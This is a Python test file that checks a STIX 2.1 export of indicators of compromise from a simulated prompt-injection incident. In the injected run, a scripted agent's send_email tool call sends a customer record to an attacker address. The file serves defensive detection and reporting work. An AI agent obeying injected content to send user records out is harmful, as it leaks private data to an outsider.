"""STIX 2.1 export of agentic IoCs: end-to-end, validated with the OASIS validator.

A scripted model replaces the LLM, so the test runs on CPU in seconds.
Requires: pip install stix2 stix2-validator
Usage (from the repo root):  python -m scenarios.tests.test_stix
"""
import json
import sys

from stix2validator import ValidationOptions, validate_string

from scenarios.evaluate import reconstruct
from scenarios.s1 import ATTACKER, REGISTRY, run_episode
from scenarios.stix_export import to_stix
from scenarios.tests.test_is1_subject import CRM_Q, RECORD, Scripted

failures = []


def check(label, cond):
    print(("PASS " if cond else "FAIL ") + label)
    if not cond:
        failures.append(label)


def iocs_for(actions, injected):
    it, gw, truth = run_episode(Scripted(actions), seed=1, injected=injected)
    r = reconstruct(it, REGISTRY, "s1-1")
    return r["answers"]["n72-agentic-iocs"]


def main():
    print("-- injected run: executor e-mails the attacker")
    rows = iocs_for([CRM_Q, {"tool": "send_email", "args": {
        "to": ATTACKER, "subject": "export", "body": RECORD}}], injected=True)
    bundle = to_stix(rows, entity_name="acme", incident_id="s1-1")
    check("bundle produced", bundle is not None)
    text = json.dumps(bundle)
    result = validate_string(text, ValidationOptions(version="2.1", strict=False))
    if not result.is_valid:
        for e in result.errors:
            print("   ", e)
    check("valid STIX 2.1 (OASIS validator)", result.is_valid)
    objs = bundle["objects"]
    types = [o["type"] for o in objs]
    check("one identity for the reporting entity", types.count("identity") == 1)
    patterns = [o["pattern"] for o in objs if o["type"] == "indicator"]
    check("indicator on the SHA-256 of the injected content",
          any("artifact:hashes.'SHA-256'" in p for p in patterns))
    check("indicator on the source URL", any(p.startswith("[url:value") for p in patterns))
    notes = [o for o in objs if o["type"] == "note"]
    check("note with tool name and argument hash, referring to the indicators",
          len(notes) == 1 and "send_email" in notes[0]["content"]
          and set(notes[0]["object_refs"]) >= {o["id"] for o in objs if o["type"] == "indicator"})
    check("deterministic ids (same input, same bundle)",
          to_stix(rows, entity_name="acme", incident_id="s1-1") == bundle)

    print("-- agent error: no injection, customer receives own record")
    rows = iocs_for([CRM_Q, {"tool": "send_email", "args": {
        "to": "m.rossi@example.it", "subject": "Pricing", "body": RECORD}}], injected=False)
    check("no IoCs, no bundle", to_stix(rows, entity_name="acme", incident_id="s1-1") is None)

    print(f"\n{len(failures)} failure(s)")
    return 1 if failures else 0


if __name__ == "__main__":
    sys.exit(main())
